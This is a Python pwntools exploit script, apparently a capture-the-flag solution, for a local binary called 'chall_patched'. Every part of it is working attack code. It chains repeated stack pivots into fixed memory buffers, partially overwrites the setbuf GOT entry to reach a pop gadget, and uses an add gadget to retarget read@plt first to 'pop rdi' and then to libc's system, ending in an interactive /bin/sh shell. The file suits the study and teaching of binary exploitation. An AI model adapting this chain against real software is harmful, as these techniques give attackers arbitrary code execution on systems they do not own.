#!/usr/bin/env python3

from pwn import *

exe = ELF("./chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe
context.terminal = ['tmux', 'splitw', '-h']

exe_rop = ROP(exe)
libc_rop = ROP(libc)
vuln = exe.symbols['vuln']
pivot = exe_rop.leave.address

libc_setbuf = libc.symbols['setbuf']
libc_read = libc.symbols['read']
libc_system = libc.symbols['system']
write_rbp = 0x40113c
pop_rdi = libc_rop.rdi.address

setbuf_plt = exe.plt['setbuf']
read_plt = exe.plt['read']
setbuf_got = exe.got['setbuf']
read_got = exe.got['read']

new_buffer = 0x404800
newer_buffer = 0x404900
newest_buffer = 0x404a00

def conn():
    '''
    r = gdb.debug([exe.path], """
b *0x4011c1
c
""")
'''
    r = process([exe.path])
    return r

def main():
    r = conn()

    if True:
        # First read: set `rbp-0x20` to `new_buffer` and re-enter read
        rbp = new_buffer + 0x20
        rip = vuln + 12
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))

    if True:
        # Second read: write our initial chain into `new_buffer` and pivot the stack there
        rbp = new_buffer    # return to [1] below
        rip = pivot

        # Third read: set `rbp-0x20` to `newer_buffer` and re-enter read ([1])
        chain = p64(newer_buffer + 0x20) + p64(vuln + 12)
        #             set `rbp-0x20` to `newer_buffer+0x20` and re-enter read ([2])
        chain += p64(newer_buffer + 0x40) + p64(vuln + 12)

        # chain will be placed at new_buffer

        r.send(chain + p64(rbp) + p64(rip))

    # payload will be placed at newer_buffer
    payload = p64(newest_buffer + 0x20) + p64(vuln + 12) \
            + p64(newest_buffer + 0x40) + p64(vuln + 12) \
            + p64(newest_buffer + 0x60) + p64(vuln + 12) \
            + p64(newest_buffer + 0x80) + p64(vuln + 12)

    if True:
        # First read of intermediate 0x40 buffer: read in data to `newer_buffer`, and pivot the stack to return control to [2]
        rbp = new_buffer + 0x10
        rip = pivot
        r.send(payload[0x00:0x20] + p64(rbp) + p64(rip))
    if True:
        # Second read of intermediate 0x40 buffer: read in data to `newer_buffer + 0x20`, and pivot the stack to return control to the chain in `payload`
        rbp = newer_buffer
        rip = pivot
        r.send(payload[0x20:0x40] + p64(rbp) + p64(rip))

    # killchain will be placed at newest_buffer
    killchain = b''

    # 1. Point `read` at (`setbuf@got.plt` + 0x20) and pre-load a pivot to return us to the killchain
    killchain += p64(setbuf_got + 0x20 + 0x20) + p64(vuln + 12)
    # 2. Point `read` at the GOT entry for `setbuf` and overwrite the low byte with `0xaa`
    killchain += p64(setbuf_got + 0x20) + p64(vuln + 12)
    # 3. Call `setbuf@plt`, which is now pointing at the `pop rbx ; pop rbp ; ret` gadget. Pop `rbx = &(pop rdi ; ret) - &read` and `rbp = &read@got.plt + 0x3d`
    binsh_offset = 0x78
    killchain += p64(setbuf_plt) + p64(pop_rdi - libc_read, signed=True) + p64(read_got + 0x3d)
    # 4. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `pop rdi`
    killchain += p64(write_rbp)
    # 5. Call `read@plt` (aka `pop rdi`). Pop `rdi = "/bin/sh\0"`
    killchain += p64(read_plt) + p64(newest_buffer + binsh_offset)
    # 6. Call `setbuf@plt` again, and pop `rbx = &(system) - &(pop rdi ; ret)` and `rbp = &read@got.plt + 0x3d`
    killchain += p64(setbuf_plt) + p64(libc_system - pop_rdi, signed=True) + p64(read_got + 0x3d)
    # 7. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `system`
    killchain += p64(write_rbp)
    # 8. Call `read@plt` (aka `system` now). Win!
    killchain += p64(read_plt)
    # /bin/sh string at the end to fix stack alignment issues
    killchain += b'/bin/sh\0'

    killchain = killchain + cyclic(0x80 - len(killchain))
    assert len(killchain) == 0x80

    if True:
        # First read of killchain: read in data to `newest_buffer`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x10
        rip = pivot
        r.send(killchain[0x00:0x20] + p64(rbp) + p64(rip))
    if True:
        # Second read of killchain: read in data to `newest_buffer + 0x20`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x20
        rip = pivot
        r.send(killchain[0x20:0x40] + p64(rbp) + p64(rip))
    if True:
        # Third read of killchain: read in data to `newest_buffer + 0x40`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x30
        rip = pivot
        r.send(killchain[0x40:0x60] + p64(rbp) + p64(rip))
    if True:
        # Fourth read of killchain: read in data to `newest_buffer + 0x60`
        rbp = newest_buffer
        rip = pivot
        r.send(killchain[0x60:0x80] + p64(rbp) + p64(rip))

    # Pre-load `rbp` and `rsp` of our final write to return control to killchain, and pivot back to `killchain + 0x10`
    if True:
        rbp = newest_buffer + 0x10
        rip = pivot

        preload_rbp = newest_buffer + 0x18
        preload_rip = pivot

        r.send(p64(preload_rbp) + p64(preload_rip) + cyclic(0x10) + p64(rbp) + p64(rip))

    # Low byte overwrite
    r.send(b'\xaa')

    r.interactive()


if __name__ == "__main__":
    main()
